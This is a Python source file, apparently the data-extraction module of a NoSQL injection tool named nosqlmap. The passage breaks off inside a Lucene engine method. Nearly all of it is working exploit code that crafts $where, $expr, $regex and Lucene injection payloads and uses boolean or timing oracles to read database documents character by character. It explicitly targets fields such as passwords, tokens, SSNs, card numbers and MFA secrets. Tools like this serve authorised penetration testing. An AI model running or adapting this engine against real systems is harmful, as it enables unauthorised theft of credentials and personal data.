"""Blind data extraction.

Every engine answers one question: "does the value of this target match ^body($)?"
through the detection oracle. Regex syntax is abstracted per dialect (PCRE for
MongoDB/CouchDB, JavaScript for $where, Lucene for Elasticsearch), so the same
readers work everywhere:

  expr    $expr/$regexMatch over any field of a pinned document (no JavaScript)
  where   $where / string-concatenated JavaScript, boolean or time oracle
  regex   $regex on the injected parameters themselves (rows walked with $nin)
  field   conditions on arbitrary sibling fields (MongoDB, CouchDB Mango)
  lucene  query_string regexp clauses (Elasticsearch / OpenSearch)

Characters are found by bisection (~7 requests per ASCII char, ~4 for hex/digits).
Progress is written to the session after every character, so runs can resume.
"""

from __future__ import annotations

import dataclasses
import datetime
import json
import math
import re
import statistics
from concurrent.futures import ThreadPoolExecutor

from nosqlmap import output
from nosqlmap.compare import BooleanOracle, TimeOracle
from nosqlmap.config import Options
from nosqlmap.detect import Detector, Finding, Injection
from nosqlmap.payloads import Ctx, rand_str
from nosqlmap.request import Payload, Point
from nosqlmap.session import NullSession, Session

PRINTABLE = (0x20, 0x7E)
EPOCH = datetime.datetime(1970, 1, 1)
MAX_LEN = 4096
HEX = [ord(c) for c in "0123456789abcdef"]
DIGITS = [ord(c) for c in "0123456789"]
COMMON_FIELDS = [
    "_id", "id", "username", "user", "login", "name", "email", "password", "pass", "passwd", "hash",
    "password_hash", "token", "apikey", "api_key", "secret", "role", "roles", "admin", "isAdmin", "first_name",
    "last_name", "phone", "address", "ssn", "card", "otp", "reset_token", "salt", "age", "status", "active",
    "verified", "balance", "credit_card", "dob", "country", "city", "ip", "last_login", "session", "jwt",
    "refresh_token", "mfa_secret", "totp_secret", "permissions", "group", "title", "description", "notes",
    "data", "value", "key", "flag", "createdAt", "updatedAt", "type",
]
KEY_PREFERENCE = ["username", "user", "login", "email", "name", "id", "_id"]
IDENT = re.compile(r"^[A-Za-z_$][\w$]*$")


# --------------------------------------------------------------- dialects

class Dialect:
    """PCRE (MongoDB, CouchDB/Erlang re)."""

    max_cp = 0x10FFFF
    any = r"[\s\S]"

    def char(self, cp: int) -> str:
        if cp < 0x80 and chr(cp).isalnum():
            return chr(cp)
        return f"\\x{cp:02x}" if cp <= 0xFF else f"\\x{{{cp:x}}}"

    def lit(self, s: str) -> str:
        return "".join(self.char(ord(c)) for c in s)

    def cls(self, lo: int, hi: int) -> str:
        return f"[{self.char(lo)}]" if lo == hi else f"[{self.char(lo)}-{self.char(hi)}]"

    def set(self, cps: list[int]) -> str:
        return "[" + "".join(self.char(c) for c in cps) + "]"

    def wrap(self, body: str, end: bool) -> str:
        return f"^{body}{'$' if end else ''}"


class JSDialect(Dialect):
    max_cp = 0xFFFF  # no 'u' flag; charCode semantics

    def char(self, cp: int) -> str:
        if cp < 0x80 and chr(cp).isalnum():
            return chr(cp)
        return f"\\x{cp:02x}" if cp <= 0xFF else f"\\u{cp:04x}"


class LuceneDialect(Dialect):
    """Lucene RegExp: implicitly anchored, backslash escapes, no \\x escapes."""

    any = "."

    def char(self, cp: int) -> str:
        c = chr(cp)
        return c if (cp < 0x80 and c.isalnum()) or cp > 0x7F else "\\" + c

    def wrap(self, body: str, end: bool) -> str:
        return body if end else body + ".*"


PCRE, JS, LUCENE = Dialect(), JSDialect(), LuceneDialect()


# ----------------------------------------------------------------- engine

class Engine:
    name = "base"
    dialect: Dialect = PCRE

    def __init__(self, det: Detector, finding: Finding, opts: Options, session: Session | None = None):
        self.det = det
        self.f = finding
        self.opts = opts
        self.session = session or NullSession()
        self.ctx = Ctx(**vars(finding.ctx))
        self.ctx.ms = int(opts.time_sec * 1000)
        self.time = finding.technique == "time"
        self.threads = 1 if self.time else max(1, opts.threads)
        if self.time:
            self._set_delay(float(opts.time_sec))
        else:
            self.oracle = BooleanOracle(det.cmp, finding.true_page, finding.false_page)
            self.timeout = None
        self.field_finder = self.fields
        points = ",".join(f"{p.location}:{p.name}" for p in finding.points)
        self.key = f"x:{self.name}:{finding.test.id if finding.test else finding.technique}:{points}"

    # ----------------------------------------------------------- oracle

    def _set_delay(self, delay: float) -> None:
        self.delay = delay
        self.ctx.ms = int(delay * 1000)
        self.oracle = TimeOracle(self.det.samples, delay)
        self.timeout = delay * 3 + max(self.det.samples) + 2

    def ask(self, inj: Injection) -> bool:
        return self.oracle(self.det.send(inj, timeout=self.timeout))

    def tune(self) -> None:
        """Time oracle: find the smallest delay that still separates TRUE from FALSE reliably."""
        if not self.time:
            return
        saved = self.session.get(f"{self.key}:delay")
        if saved:
            self._set_delay(saved)
            output.info(f"using delay {saved:.2f}s from session")
            return
        jitter = statistics.pstdev(self.det.samples) if len(self.det.samples) > 1 else 0.0
        floor = max(0.2, 8 * jitter + 0.1)
        for d in sorted({0.25, 0.5, 1.0, 2.0} | {float(self.opts.time_sec)}):
            if d < floor or d > self.opts.time_sec:
                continue
            self._set_delay(d)
            if all(self.truth_check(True) and not self.truth_check(False) for _ in range(3)):
                break
        else:
            self._set_delay(float(self.opts.time_sec))
        output.info(f"time-based extraction will use a {self.delay:.2f}s delay")
        self.session.set(f"{self.key}:delay", self.delay)

    def truth_check(self, value: bool) -> bool:
        """Send an always-true / always-false condition (time tuning)."""
        raise NotImplementedError

    # ------------------------------------------------- the one primitive

    def test(self, tgt, body: str, end: bool) -> bool:
        raise NotImplementedError

    def fields(self, row) -> list[str]:
        return list(self.opts.fields)

    # ---------------------------------------------------------- readers

    def _cls(self, lo: int, hi: int) -> str:
        return self.dialect.cls(lo, hi)

    def _bisect(self, ask_range, cands: list[int] | None) -> str:
        if cands:
            a, b = 0, len(cands) - 1
            while a < b:
                m = (a + b) // 2
                if ask_range(cands[a], cands[m]):
                    b = m
                else:
                    a = m + 1
            return chr(cands[a])
        lo, hi = PRINTABLE
        if not ask_range(lo, hi):
            lo, hi = 0, self.dialect.max_cp
        while lo < hi:
            mid = (lo + hi) // 2
            if ask_range(lo, mid):
                hi = mid
            else:
                lo = mid + 1
        return chr(lo)

    def _charset(self, tgt, prefix: str = "") -> list[int] | None:
        """One or two cheap requests that can cut every later character from 7 to 4 requests."""
        d = self.dialect
        if self.test(tgt, d.lit(prefix) + d.set(HEX) + "*", True):
            if self.test(tgt, d.lit(prefix) + d.set(DIGITS) + "*", True):
                return DIGITS
            return HEX
        return None

    def read_pinned(self, tgt, label: str) -> str:
        """The target is a single document: length first, then positions in parallel."""
        ck = f"{self.key}:part:{label}"
        state = self.session.get(ck) or {}
        d = self.dialect
        n = state.get("len")
        if n is None:
            lo, hi = 0, 1
            while self.test(tgt, f"{d.any}{{{hi},}}", False):
                lo, hi = hi, hi * 2
                if hi > MAX_LEN:
                    output.warn(f"{label}: value longer than {MAX_LEN} characters, truncating")
                    break
            while hi - lo > 1:
                mid = (lo + hi) // 2
                lo, hi = (mid, hi) if self.test(tgt, f"{d.any}{{{mid},}}", False) else (lo, mid)
            n = lo
            state = {"len": n, "chars": {}, "cands": self._charset(tgt) if n >= 6 else None}
            self.session.set(ck, state)
        chars: dict = state["chars"]
        cands = state.get("cands")

        def one(i: int) -> str:
            key = str(i)
            if key in chars:
                return chars[key]
            c = self._bisect(lambda lo, hi: self.test(tgt, f"{d.any}{{{i}}}{self._cls(lo, hi)}", False), cands)
            chars[key] = c
            self.session.set(ck, state)
            return c

        if self.threads > 1:
            with ThreadPoolExecutor(self.threads) as ex:
                value = "".join(ex.map(one, range(n)))
        else:
            value = ""
            for i in range(n):
                value += one(i)
                self._progress(label, value)
            self._progress_clear(label, value)
        return self._verify(tgt, label, value, pinned=True)

    def read_prefix(self, tgt, label: str) -> str:
        """Any matching document may answer: grow a prefix so all answers stay consistent."""
        ck = f"{self.key}:part:{label}"
        state = self.session.get(ck) or {}
        d = self.dialect
        value = state.get("prefix", "")
        if "cands" not in state:
            state = {"prefix": value, "cands": self._charset(tgt)}
            self.session.set(ck, state)
        cands = state["cands"]
        tail = d.set(cands) + "*" if cands else None
        while len(value) < MAX_LEN:
            if self.test(tgt, d.lit(value), True):
                break
            nxt = d.lit(value) + (d.set(cands) if cands else d.any)
            if not self.test(tgt, nxt + (tail or ""), bool(tail)):
                break
            value += self._bisect(
                lambda lo, hi: self.test(tgt, d.lit(value) + self._cls(lo, hi) + (tail or ""), bool(tail)), cands)
            state["prefix"] = value
            self.session.set(ck, state)
            self._progress(label, value)
        self._progress_clear(label, value)
        return self._verify(tgt, label, value, pinned=False)

    def _verify(self, tgt, label: str, value: str, pinned: bool) -> str:
        if not self.time:
            return value
        if self.test(tgt, self.dialect.lit(value), True):
            return value
        if self.delay >= self.opts.time_sec * 2:
            output.warn(f"{label}: value {value!r} could not be verified, the result may be wrong")
            return value
        output.warn(f"{label}: verification failed, increasing delay and reading again")
        self._set_delay(min(self.delay * 2, self.opts.time_sec * 2))
        self.session.set(f"{self.key}:delay", self.delay)
        self.session.delete_prefix(f"{self.key}:part:{label}")
        return self.read_pinned(tgt, label) if pinned else self.read_prefix(tgt, label)

    @staticmethod
    def _progress(label: str, value: str) -> None:
        if output.console.is_terminal:
            output.console.print(f"\r[dim]{label}: {value}[/dim]", end="")

    @staticmethod
    def _progress_clear(label: str, value: str) -> None:
        if output.console.is_terminal:
            output.console.print("\r" + " " * (len(label) + len(value) + 2) + "\r", end="")

    def read_number_with(self, ge, integer: bool = False) -> str | None:
        """Bisect a number given ge(x) -> value >= x. Returns None when ge(-inf) is not True."""
        if ge(float("-inf")) is not True:
            return None
        lo, hi = (0, 1) if ge(0) else (-1, 0)
        if lo == 0:
            while ge(hi):
                lo, hi = hi, hi * 2
        else:
            while not ge(lo):
                hi, lo = lo, lo * 2
        while hi - lo > 1:
            mid = (lo + hi) // 2
            lo, hi = (mid, hi) if ge(mid) else (lo, mid)
        nxt = math.nextafter(float(lo), math.inf)
        if integer or abs(lo) >= 2 ** 52 or not ge(nxt):
            return str(lo)
        a, b = float(lo), float(hi)
        for _ in range(40):
            m = (a + b) / 2
            a, b = (m, b) if ge(m) else (a, m)
        return repr(round(a, 6))

    # --------------------------------------------------------- caching

    def cached(self, name: str, fn):
        key = f"{self.key}:val:{name}"
        hit = self.session.get(key)
        if hit is not None:
            return hit
        val = fn()
        self.session.set(key, val)
        return val

    def dump(self) -> tuple[list[str], list[dict]]:
        raise NotImplementedError


def _row_line(row: dict) -> str:
    return "  ".join(f"{k}={v!r}" for k, v in row.items())


# ------------------------------------------------------- document engines

class DocumentEngine(Engine):
    """Engines that can pin a document by _id and read any of its fields."""

    def ids(self) -> list[str]:
        found: list[str] = self.session.get(f"{self.key}:ids") or []
        if found:
            output.info(f"resumed {len(found)} document id(s) from session")
        if self.session.get(f"{self.key}:ids_done"):
            return found
        while len(found) < self.opts.max_rows:
            tgt = self.target(None, "_id", found)
            if not self.test(tgt, "", False):
                break
            val = self.read_prefix(tgt, f"_id#{len(found)}")
            if not val or val in found:
                break
            output.info(f"found document _id {val}")
            found.append(val)
            self.session.set(f"{self.key}:ids", found)
            self.session.delete_prefix(f"{self.key}:part:_id#")
        self.session.set(f"{self.key}:ids_done", True)
        return found

    def target(self, row, field, exclude=None):
        return (row, field, exclude or [])

    def same_schema(self, row: str, fields: list[str]) -> bool:
        """Cheap check that a document has exactly these fields (in this order)."""
        return False

    def read_value(self, row: str, field: str) -> str:
        return self.read_pinned(self.target(row, field), f"{row}:{field}")

    def schema(self, row: str, previous: list[str] | None) -> list[str]:
        if self.opts.fields:
            return list(self.opts.fields)
        key = f"{self.key}:schema:{row}"
        cached = self.session.get(key)
        if cached is not None:
            return cached
        if previous and self.same_schema(row, previous):
            fields = previous
        else:
            if previous:
                output.info(f"document {row} has a different set of fields")
            fields = self.field_finder(row)
        self.session.set(key, fields)
        return fields

    def dump(self) -> tuple[list[str], list[dict]]:
        ids = self.ids()
        rows, cols = [], ["_id"]
        fields: list[str] | None = None
        for rid in ids:
            fields = self.schema(rid, fields)
            row = {"_id": rid}
            for fld in fields:
                if fld == "_id":
                    continue
                if fld not in cols:
                    cols.append(fld)
                row[fld] = self.cached(f"{rid}:{fld}", lambda: self.read_value(rid, fld))
            output.success(_row_line(row))
            rows.append(row)
        return cols, rows


MONGO_TYPES = ["string", "int", "long", "double", "decimal", "bool", "date", "objectId", "null", "object", "array",
               "missing", "timestamp", "binData", "regex", "javascript", "symbol", "minKey", "maxKey", "undefined"]
NUMERIC = ("int", "long", "double", "decimal")
MAX_DEPTH = 3
MAX_ITEMS = 100


class ExprEngine(DocumentEngine):
    """$expr + $regexMatch: any field of any document, no server-side JavaScript.

    JSON bodies carry arbitrarily deep expressions. Bracket syntax (query/form) is limited to
    depth 5 by qs, so there documents are pinned either by prefixing _id ($concat) or, when the
    injected parameter's own value is unique, by sending that value as the parameter itself;
    the latter frees enough depth for key listing and array access.
    """

    name = "expr"

    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self.point = self.f.points[0]
        self.json = self.point.location == "json"
        self.own = str(self.point.path[-1])

    # ------------------------------------------------------- transport

    def _send_expr(self, expr, pin: str | None = None) -> bool:
        sib = {"$expr": expr}
        if pin is None:
            return self.ask(self.f.companions + [(self.point, Payload(keep_value=True, sibling=sib))])
        rest = [(p, pl) for p, pl in self.f.companions if p != self.point]
        return self.ask(rest + [(self.point, Payload(value=pin, sibling=sib))])

    def truth_check(self, value: bool) -> bool:
        return self._send_expr({"$eq": [1, 1 if value else 2]})

    def _str(self, expr):
        if self.json:
            return {"$convert": {"input": expr, "to": "string", "onError": "[object]", "onNull": "null"}}
        return {"$toString": expr}

    # tgt = (row | None, src, exclude_ids) with src = field | ("raw", expr) | ("pin", value, expr)
    def test(self, tgt, body: str, end: bool) -> bool:
        row, src, exclude = tgt
        excl = f"(?!(?:{'|'.join(PCRE.lit(e) for e in exclude)})$)" if exclude else ""
        tail = "$" if end else ""
        if isinstance(src, tuple) and src[0] == "pin":
            return self._send_expr({"$regexMatch": {"input": src[2], "regex": f"^{excl}{body}{tail}"}}, pin=src[1])
        inp = src[1] if isinstance(src, tuple) else self._str(f"${src}")
        if row is not None:
            inp = {"$concat": [{"$toString": "$_id"}, "|", inp]}
            regex = f"^{PCRE.lit(row)}\\|{excl}{body}{tail}"
        else:
            regex = f"^{excl}{body}{tail}"
        return self._send_expr({"$regexMatch": {"input": inp, "regex": regex}})

    # ----------------------------------------------------------- pinning

    def _pin(self, row: str) -> str | None:
        """Form mode: the injected parameter's own value, if it identifies this document alone."""
        if self.json or not self.point.can_object:
            return None

        def find() -> str | None:
            if self._type(row, f"${self.own}") != "string":
                return ""
            v = self.read_pinned(self.target(row, self.own), f"{row}:{self.own}")
            dup = self._send_expr({"$ne": [{"$toString": "$_id"}, row]}, pin=v)
            return "" if dup else v
        return self.cached(f"{row}:pin", find) or None

    # ------------------------------------------------------------- types

    def _type(self, row: str, expr) -> str:
        inp = ("raw", {"$type": expr})
        lo, hi = 0, len(MONGO_TYPES)
        if not self.test((row, inp, []), f"(?:{'|'.join(MONGO_TYPES)})", True):
            return "unknown"
        while hi - lo > 1:
            mid = (lo + hi) // 2
            if self.test((row, inp, []), f"(?:{'|'.join(MONGO_TYPES[lo:mid])})", True):
                hi = mid
            else:
                lo = mid
        return MONGO_TYPES[lo]

    def _sub(self, expr, key: str):
        if isinstance(expr, str) and "." not in key and not key.startswith("$"):
            return f"{expr}.{key}"
        return {"$getField": {"field": {"$literal": key}, "input": expr}}

    def read_value(self, row: str, field: str) -> str:
        v = self._read_any(row, f"${field}", f"{row}:{field}", 0)
        return v if isinstance(v, str) else json.dumps(v, ensure_ascii=False)

    def _read_any(self, row: str, expr, label: str, depth: int):
        t = self._type(row, expr)
        if t == "missing":
            return ""
        if t == "null":
            return None
        if t == "object" and depth < MAX_DEPTH:
            keys = self._obj_keys(row, expr, label)
            if keys is not None:
                return {k: self._read_any(row, self._sub(expr, k), f"{label}.{k}", depth + 1) for k in keys}
        if t == "array" and depth < MAX_DEPTH:
            items = self._array(row, expr, label, depth)
            if items is not None:
                return items
        if t in ("object", "array"):
            return f"<{t}>"
        s = self.read_pinned((row, ("raw", self._str(expr)), []), label)
        if depth == 0:
            return s
        if t in NUMERIC:
            try:
                return int(s) if t in ("int", "long") else float(s)
            except ValueError:
                return s
        return (s == "true") if t == "bool" else s

    def _array(self, row: str, expr, label: str, depth: int):
        if self.json:
            size = {"$size": {"$cond": [{"$isArray": expr}, expr, []]}}  # $size errors on non-arrays elsewhere
            n = int(self.read_pinned((row, ("raw", {"$toString": size}), []), f"{label}#len") or 0)
            return [self._read_any(row, {"$arrayElemAt": [expr, i]}, f"{label}[{i}]", depth + 1)
                    for i in range(min(n, MAX_ITEMS))]
        pin = self._pin(row)
        if pin is None or not isinstance(expr, str):
            return None
        n = 0  # $expr[$gte][0][$size]=$f & $expr[$gte][1][$toInt]=n
        while n < MAX_ITEMS and self._send_expr({"$gte": [{"$size": expr}, {"$toInt": str(n + 1)}]}, pin=pin):
            n += 1
        out = []
        for i in range(n):
            # no $toString here: `$expr[$regexMatch][input][$arrayElemAt][1][$toInt]` is exactly depth 5
            elem = {"$arrayElemAt": [expr, {"$toInt": str(i)}]}
            if self._send_expr({"$regexMatch": {"input": elem, "regex": ""}}, pin=pin):
                out.append(self.read_pinned((None, ("pin", pin, elem), []), f"{label}[{i}]"))
            elif self._send_expr({"$isNumber": elem}, pin=pin):
                def ge(x, elem=elem):
                    if x == float("-inf"):
                        return True
                    return self._send_expr({"$gte": [elem, {"$toDouble": repr(float(x))}]}, pin=pin)
                num = self.read_number_with(ge)
                out.append(float(num) if num and "." in num else int(num))
            else:
                out.append("<object>")
        return out

    # ------------------------------------------------------------ fields

    def _obj_keys(self, row: str, expr, label: str) -> list[str] | None:
        if self.json:
            names = []
            for i in range(64):
                key = {"$getField": {"field": "k", "input": {"$arrayElemAt": [{"$objectToArray": expr}, i]}}}
                tgt = (row, ("raw", {"$ifNull": [key, ""]}), [])
                if not self.test(tgt, PCRE.any, False):
                    break
                names.append(self.read_pinned(tgt, f"{label}:key{i}"))
            return names
        pin = self._pin(row)
        if pin is None or not isinstance(expr, str):
            return None
        return self._cmp_keys(expr, pin, label)

    def _cmp_keys(self, expr: str, pin: str | None, label: str) -> list[str]:
        """Compare {k, v} pairs from $objectToArray as BSON objects against {k: probe}; this bisects
        key names while `$expr[$gte][0][$arrayElemAt][1][$toInt]=i` stays within qs depth 5.
        Without a pin it yields the largest key name per position across matching documents."""
        def ge(i: int, probe: str) -> bool:
            elem = {"$arrayElemAt": [{"$objectToArray": expr}, {"$toInt": str(i)}]}
            return self._send_expr({"$gte": [elem, {"k": probe}]}, pin=pin)

        names = []
        for i in range(64):
            if not ge(i, ""):
                break
            value = ""
            while len(value) < 256 and ge(i, value + "\x01"):
                lo, hi = PRINTABLE
                if not (ge(i, value + chr(lo)) and not ge(i, value + chr(hi + 1))):
                    lo, hi = 1, 0xFFFF
                while lo < hi:  # largest c with key >= value + c
                    mid = (lo + hi + 1) // 2
                    lo, hi = (mid, hi) if ge(i, value + chr(mid)) else (lo, mid - 1)
                value += chr(lo)
                self._progress(f"{label} key #{i}", value)
            self._progress_clear(f"{label} key #{i}", value)
            names.append(value)
        return names

    def fields(self, row: str) -> list[str]:
        if self.json:
            names = self._obj_keys(row, "$$ROOT", row) or []
        else:
            pin = self._pin(row)
            if pin is not None:
                names = self._cmp_keys("$$ROOT", pin, row)
            else:
                # no unique pin: candidates from every document, then keep what this one has
                cands = self.cached("cmpkeys", lambda: self._cmp_keys("$$ROOT", None, "keys"))
                cands += [f for f in COMMON_FIELDS if f not in cands]
                names = [f for f in cands if self._type(row, f"${f}") != "missing"]
        output.info(f"fields of {row}: {', '.join(names)}")
        return names

    def same_schema(self, row: str, fields: list[str]) -> bool:
        if self.json:
            keys = {"$reduce": {"input": {"$map": {"input": {"$objectToArray": "$$ROOT"}, "as": "f", "in": "$$f.k"}},
                                "initialValue": "", "in": {"$concat": ["$$value", ",", "$$this"]}}}
            return self.test((row, ("raw", keys), []), PCRE.lit("," + ",".join(fields)), True)
        pin = self._pin(row)
        if pin is None:
            return all(self._type(row, f"${f}") != "missing" for f in fields)

        def ge(i: int, probe: str) -> bool:
            elem = {"$arrayElemAt": [{"$objectToArray": "$$ROOT"}, {"$toInt": str(i)}]}
            return self._send_expr({"$gte": [elem, {"k": probe}]}, pin=pin)
        if ge(len(fields), ""):
            return False
        return all(ge(i, f) and not ge(i, f + "\x01") for i, f in enumerate(fields))


class WhereEngine(DocumentEngine):
    """JavaScript conditions through the finding's template ($where or string concatenation)."""

    name = "where"
    dialect = JS

    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self.point = self.f.points[0]

    def _send(self, cond: str) -> bool:
        return self.ask(self.f.companions + [(self.point, self.f.test.template(self.ctx, cond))])

    def truth_check(self, value: bool) -> bool:
        return self._send("1==1" if value else "1==2")

    @staticmethod
    def _id_js() -> str:
        return "(this._id&&this._id.str||String(this._id))"

    def _field_js(self, field) -> str:
        if isinstance(field, tuple):
            return field[1]
        acc = f"this.{field}" if IDENT.match(field) else \
            f"this[String.fromCharCode({','.join(str(ord(c)) for c in field)})]"
        if field == "_id":
            return self._id_js()
        return f"(typeof {acc}=='object'?JSON.stringify({acc}):String({acc}))"

    def _re(self, pattern: str) -> str:
        """A JS regex. In a URI path a '/' would travel as %2F, which many servers reject or
        normalise, so there the pattern is built from char codes instead of a /literal/."""
        if self.point.location == "path":
            return f"RegExp(String.fromCharCode({','.join(str(ord(c)) for c in pattern)}))"
        return f"/{pattern}/"

    def test(self, tgt, body: str, end: bool) -> bool:
        row, field, exclude = tgt
        conds = []
        if row is not None:
            conds.append(f"{self._re(f'^{JS.lit(row)}$')}.test({self._id_js()})")
        if exclude:
            conds.append(f"!{self._re('^(?:' + '|'.join(JS.lit(e) for e in exclude) + ')$')}.test({self._id_js()})")
        conds.append(f"{self._re(JS.wrap(body, end))}.test({self._field_js(field)})")
        return self._send("&&".join(conds))

    def same_schema(self, row: str, fields: list[str]) -> bool:
        keys = ("js", "Object.keys(this).join(String.fromCharCode(44))")
        return self.test((row, keys, []), JS.lit(",".join(fields)), True)

    def fields(self, row: str) -> list[str]:
        names = []
        for i in range(64):
            tgt = (row, ("js", f"(Object.keys(this)[{i}]||'')"), [])
            if not self.test(tgt, JS.any, False):
                break
            names.append(self.cached(f"{row}:key{i}", lambda: self.read_pinned(tgt, f"{row}:key{i}")))
        output.info(f"fields: {', '.join(names)}")
        return names


# ---------------------------------------------------------- keyed engines

class KeyedEngine(Engine):
    """Engines without document ids: rows are values of a key field, other fields are read
    with the key pinned. tgt = (field, pins {field: value}, exclude [values])."""

    def key_field(self) -> str:
        raise NotImplementedError

    def exists(self, field: str) -> bool:
        return self.test((field, {}, []), "", False)

    skip_fields: tuple[str, ...] = ()

    def fields(self, _row=None) -> list[str]:
        if self.opts.fields:
            return list(self.opts.fields)
        if getattr(self, "_fields", None) is None:
            output.info("probing common field names")
            self._fields = [f for f in COMMON_FIELDS if f not in self.skip_fields and self.exists(f)]
            output.info(f"fields: {', '.join(self._fields) or 'none found'}")
        return self._fields

    def num_ge(self, field: str, pins: dict, x: float) -> bool | None:
        """field >= x for a document matching pins; None when the engine cannot compare numbers."""
        return None

    def read_number(self, field: str, pins: dict) -> str | None:
        return self.read_number_with(lambda x: self.num_ge(field, pins, x))

    def read_field(self, field: str, pins: dict, label: str) -> str:
        val = self.read_prefix((field, pins, []), label)
        if val == "":
            num = self.read_number(field, pins)
            if num is not None:
                return num
        return val

    def dump(self) -> tuple[list[str], list[dict]]:
        key = self.key_field()
        others = [f for f in (self.session.get(f"{self.key}:fields") or self.fields())
                  if f != key and f"{f}.keyword" != key]
        self.session.set(f"{self.key}:fields", others)
        cols = [key] + others
        rows = self.session.get(f"{self.key}:rows") or []
        seen = [r[key] for r in rows]
        if rows:
            output.info(f"resumed {len(rows)} row(s) from session")
        output.info(f"dumping with the {self.name} engine, rows keyed by '{key}'")
        while len(rows) < self.opts.max_rows and not self.session.get(f"{self.key}:done"):
            if not self.test((key, {}, seen), "", False):
                break
            val = self.read_prefix((key, {}, seen), f"{key}#{len(rows)}")
            if val in seen:
                break
            row = {key: val}
            for o in others:
                row[o] = self.cached(f"{val}:{o}", lambda: self.read_field(o, {key: val}, f"{val}:{o}"))
            seen.append(val)
            rows.append(row)
            self.session.set(f"{self.key}:rows", rows)
            self.session.delete_prefix(f"{self.key}:part:{key}#")
            output.success(_row_line(row))
        self.session.set(f"{self.key}:done", True)
        return cols, rows


class RegexEngine(KeyedEngine):
    """$regex on the injected parameters themselves; the other injected parameters get a wildcard."""

    name = "regex"

    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self.by_name = {p.name: p for p in self.f.points}

    def key_field(self) -> str:
        return self.f.points[0].name

    def fields(self, _row=None) -> list[str]:
        return [p.name for p in self.f.points]

    def truth_check(self, value: bool) -> bool:
        return self.test((self.key_field(), {}, []), "" if value else rand_str(12), not value)

    def test(self, tgt, body: str, end: bool) -> bool:
        field, pins, exclude = tgt
        inj: Injection = []
        for p in self.f.points:
            if p.name == field:
                v = {"$regex": PCRE.wrap(body, end)}
                if exclude:
                    v["$nin"] = exclude
                inj.append((p, Payload(value=v)))
            elif p.name in pins:
                inj.append((p, Payload(value=pins[p.name])))
            else:
                inj.append((p, Payload(value={"$ne": rand_str()})))
        return self.ask(self.f.companions + inj)

    def usable(self) -> bool:
        k = self.key_field()
        return self.test((k, {}, []), "", False) and not self.test((k, {}, []), rand_str(12), True)


class FieldEngine(KeyedEngine):
    """Arbitrary field conditions as siblings of the injected parameter (MongoDB, CouchDB Mango)."""

    name = "field"

    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self.point = self.f.points[0]
        self.own = str(self.point.path[-1])
        self.json = self.point.location == "json"
        self._key = None
        self._twin: FieldEngine | bool | None = None

    def _send(self, conds: dict) -> bool:
        value = conds.pop(self.own, None)
        if value is not None:
            pl = Payload(value=value, sibling=conds or None)
            return self.ask([(p, x) for p, x in self.f.companions if p != self.point] + [(self.point, pl)])
        return self.ask(self.f.companions + [(self.point, Payload(keep_value=True, sibling=conds))])

    def truth_check(self, value: bool) -> bool:
        if self.json:  # Mango never matches a missing field with $ne, but $exists works everywhere
            return self._send({"_id": {"$exists": value}})
        return self._send({self.ctx.rand: {"$ne" if value else "$eq": self.ctx.num}})

    def test(self, tgt, body: str, end: bool) -> bool:
        field, pins, exclude = tgt
        cond = {"$regex": PCRE.wrap(body, end)}
        if exclude:
            cond["$nin"] = exclude
        conds = {k: v for k, v in pins.items()}
        conds[field] = cond
        return self._send(conds)

    def exists(self, field: str) -> bool:
        if self.json:
            return self._send({field: {"$exists": True}})
        # strings via $regex, numbers via $type (both MongoDB and Mango accept the "number" alias)
        return super().exists(field) or self._send({field: {"$type": "number"}})

    def read_field(self, field: str, pins: dict, label: str) -> str:
        val = super().read_field(field, pins, label)
        if val == "" and not self.json and self._send({**pins, field: {"$type": "number"}}):
            return "<number: the endpoint only takes strings, numbers cannot be compared>"
        return val

    def _json_twin(self) -> "FieldEngine | None":
        """Form bodies carry only strings, which never compare with numbers. Many endpoints also
        accept JSON, so try the same injection as a JSON body and use that for numeric reads."""
        if self._twin is None:
            self._twin = False
            req = self.det.req
            if req.body_kind == "form" and self.point.location == "form":
                det2 = Detector(self.det.client, req.as_json(), self.opts)
                det2.cmp, det2.samples, det2.baseline = self.det.cmp, self.det.samples, self.det.baseline

                def conv(p: Point) -> Point:
                    return Point("json", p.path, p.original) if p.location == "form" else p
                f2 = dataclasses.replace(
                    self.f, points=[conv(p) for p in self.f.points],
                    companions=[(conv(p), pl) for p, pl in self.f.companions], request=det2.req)
                twin = FieldEngine(det2, f2, self.opts)
                if twin.truth_check(True) and not twin.truth_check(False):
                    output.info("endpoint also accepts JSON; reading numeric fields through a JSON body")
                    self._twin = twin
        return self._twin or None

    def num_ge(self, field: str, pins: dict, x: float) -> bool | None:
        if not self.json:
            twin = self._json_twin()
            return twin.num_ge(field, pins, x) if twin else None
        if x == float("-inf"):
            return self._send({**pins, field: {"$type": "number"}}) or None
        return self._send({**pins, field: {"$gte": x}})

    def key_field(self) -> str:
        if self._key:
            return self._key
        for cand in ("_id", self.own):
            if self.test((cand, {}, []), "", False) and not self.test((cand, {}, []), rand_str(12), True):
                self._key = cand
                return cand
        self._key = self.own
        return self._key


class LuceneEngine(KeyedEngine):
    """Lucene clauses injected into a query_string query (Elasticsearch / OpenSearch).

    keyword fields are read with regexp, text fields through their .keyword subfield when the
    mapping has one, otherwise as the set of analyzed tokens (complement '&~' excludes found ones).
    Numbers and dates are read with range bisection, booleans with term queries.
    _id is not searchable with regexp/prefix/range in Elasticsearch, so it cannot be extracted.
    """

    name = "lucene"
    dialect = LUCENE
    skip_fields = ("_id",)

    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self.point = self.f.points[0]
        self._key = None
        self._resolved: dict[str, str] = {}

    def _send(self, clause: str) -> bool:
        return self.ask(self.f.companions + [(self.point, self.f.test.template(self.ctx, clause))])

    def truth_check(self, value: bool) -> bool:
        return self._send("*:*" if value else f"{self.ctx.rand}:{self.ctx.rand}")

    @staticmethod
    def _quote(v: str) -> str:
        return '"' + v.replace("\\", "\\\\").replace('"', '\\"') + '"'

    @staticmethod
    def _field(f: str) -> str:
        return re.sub(r"([^\w.])", r"\\\1", f)

    def _pins(self, pins: dict) -> str:
        return "".join(f" AND {self._field(k)}:{self._quote(v)}" for k, v in pins.items())

    def resolve(self, field: str) -> str:
        """Prefer the un-analyzed .keyword subfield that default dynamic mappings create."""
        if field not in self._resolved:
            kw = f"{field}.keyword"
            self._resolved[field] = kw if self._send(f"_exists_:{self._field(kw)}") else field
        return self._resolved[field]

    # tgt = (field, pins, exclude_values[, exclude_tokens])
    def test(self, tgt, body: str, end: bool) -> bool:
